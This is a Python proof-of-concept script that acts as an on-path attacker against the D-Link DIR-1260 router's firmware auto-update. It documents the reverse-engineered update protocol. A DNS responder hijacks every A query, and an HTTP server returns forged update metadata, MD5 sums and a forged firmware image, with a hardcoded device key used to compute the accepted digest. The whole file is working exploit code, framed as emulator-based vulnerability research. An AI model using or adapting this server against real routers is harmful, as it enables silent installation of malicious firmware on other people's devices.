#!/usr/bin/env python3
"""Stand-in for the on-path (MITM) attacker in the DIR-1260 auto-update PoC.

It imitates http://fwupdate.dlink.ru. The protocol was recovered from
libglobal.so:d_firmware_autoupdate_check (0x2a364) and its helpers (0x2a128, 0x2a2b0):

    GET <server>/dislocation              -> { "<profile>": "<dir>", ... }
    GET <server>/<dir>/exclude            -> { "<version>": ..., ... }   (empty: update allowed)
    GET <server>/<dir>/latest             -> { "link": "<fw name>" }
    GET <server>/<dir>/<fw name>.des      -> { "extension": "bin", "version": "...", "md5sum": "..." }
    GET <server>/<dir>/<fw name>.<ext>    -> firmware image

Run it inside a loopback-only network namespace together with QEMU (see vmd.py): the guest
reaches it through the slirp host address (192.168.0.2) after two transparent DNAT rules in the
guest (UDP/53 and TCP/80), so the device configuration itself is never touched.

UDP/53 answers every A query with 203.0.113.53 (TEST-NET-3); the HTTP connection is redirected
to this server regardless of the resolved address, which is what an on-path attacker does.
"""
import hashlib
import http.server
import json
import os
import socket
import struct
import sys
import threading
import time

ATTACKER_IP_FOR_DNS = "203.0.113.53"


class State(object):
    def __init__(self, config_path, log_path):
        self.cfg = {}
        self.log_path = log_path
        self.lock = threading.Lock()
        self.hits = []
        self.load(config_path)

    def load(self, config_path):
        with open(config_path) as f:
            self.cfg = json.load(f)
        raw = open(self.cfg["firmware"], "rb").read()
        body = raw[:-0x14]
        key = bytes.fromhex("feb007bdabac4b40bff2b216aa23e597")
        self.cfg["md5sum"] = hashlib.md5(raw).hexdigest()
        self.cfg["size"] = len(raw)
        self.cfg["device_digest"] = hashlib.md5(key + body).hexdigest()
        self.cfg["stored_digest"] = raw[-0x14:-4].hex()
        self.raw = raw

    def log(self, line):
        with self.lock:
            line = "%s %s" % (time.strftime("%H:%M:%S"), line)
            self.hits.append(line)
            with open(self.log_path, "a") as f:
                f.write(line + "\n")
            sys.stdout.write("[fake-server] " + line + "\n")
            sys.stdout.flush()


def dns_responder(state, bind=("127.0.0.1", 53)):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind(bind)
    s.settimeout(1.0)
    while True:
        try:
            data, addr = s.recvfrom(4096)
        except socket.timeout:
            continue
        if len(data) < 12:
            continue
        tid = data[:2]
        i = 12
        labels = []
        while i < len(data) and data[i]:
            n = data[i]
            labels.append(data[i + 1:i + 1 + n].decode("latin1"))
            i += 1 + n
        qname = ".".join(labels)
        qtype = struct.unpack("!H", data[i + 1:i + 3])[0] if i + 3 <= len(data) else 0
        if qtype != 1:
            continue
        flags = struct.unpack("!H", data[2:4])[0] | 0x8180
        header = tid + struct.pack("!HHHHH", flags, 1, 1, 0, 0)
        answer = b"\xc0\x0c" + struct.pack("!HHIH", 1, 1, 60, 4) + socket.inet_aton(ATTACKER_IP_FOR_DNS)
        s.sendto(header + data[12:i + 3] + answer, addr)
        state.log("DNS  %-15s query A %s -> %s (hijacked answer)" % (addr[0], qname, ATTACKER_IP_FOR_DNS))


class Handler(http.server.BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    state = None

    def log_message(self, fmt, *args):  # silence default stderr logging
        pass

    def _send(self, code, ctype, body, head):
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Connection", "close")
        self.end_headers()
        self.wfile.write(body)
        self.wfile.flush()
        self.close_connection = True
        self.state.log("HTTP %-15s %s %s -> %d (%d bytes) [%s]" % (
            self.client_address[0], self.command, self.path, code, len(body), head))

    def do_GET(self):
        st = self.state
        cfg = st.cfg
        host = self.headers.get("Host", "")
        ua = self.headers.get("User-Agent", "")
        if host:
            st.log("HTTP %-15s   Host: %s  User-Agent: %s" % (self.client_address[0], host, ua))
        path = self.path.split("?")[0]
        prof, d, name, ver = cfg["profile"], cfg["dir"], cfg["name"], cfg["version"]
        if path == "/dislocation":
            # d_firmware_autoupdate_check searches the answer as whitespace separated tokens
            # (helper 0x229b0 = token lookup), not as JSON; bodies can be overridden by config
            body = cfg.get("dislocation_body", json.dumps({prof: d})).encode()
            self._send(200, "application/json", body, "forged device table")
        elif path == "/%s/exclude" % d:
            body = cfg.get("exclude_body", json.dumps({})).encode()
            self._send(200, "application/json", body, "no excluded versions")
        elif path == "/%s/latest" % d:
            body = cfg.get("latest_body", json.dumps({"link": name})).encode()
            self._send(200, "application/json", body, "forged 'latest' link")
        elif path == "/%s/%s.des" % (d, name):
            body = json.dumps({"extension": "bin", "version": ver, "md5sum": cfg["md5sum"]}).encode()
            self._send(200, "application/json", body, "forged .des: version %s, md5sum of forged image" % ver)
        elif path == "/%s/%s.bin" % (d, name):
            self._send(200, "application/octet-stream", st.raw, "FORGED FIRMWARE IMAGE served")
        else:
            self._send(404, "text/plain", b"not found\n", "unknown path")


class ThreadedHTTP(http.server.ThreadingHTTPServer):
    daemon_threads = True
    allow_reuse_address = True


def start(state, http_bind=("127.0.0.1", 80), dns_bind=("127.0.0.1", 53)):
    Handler.state = state
    httpd = ThreadedHTTP(http_bind, Handler)
    t = threading.Thread(target=httpd.serve_forever, daemon=True)
    t.start()
    if dns_bind:
        t2 = threading.Thread(target=dns_responder, args=(state, dns_bind), daemon=True)
        t2.start()
    return httpd


if __name__ == "__main__":
    # standalone use: fake_server.py <config.json> <log file> [http port] [dns port]
    st = State(sys.argv[1], sys.argv[2])
    start(st, ("127.0.0.1", int(sys.argv[3]) if len(sys.argv) > 3 else 8080),
          ("127.0.0.1", int(sys.argv[4])) if len(sys.argv) > 4 else None)
    print("fake server running")
    while True:
        time.sleep(3600)
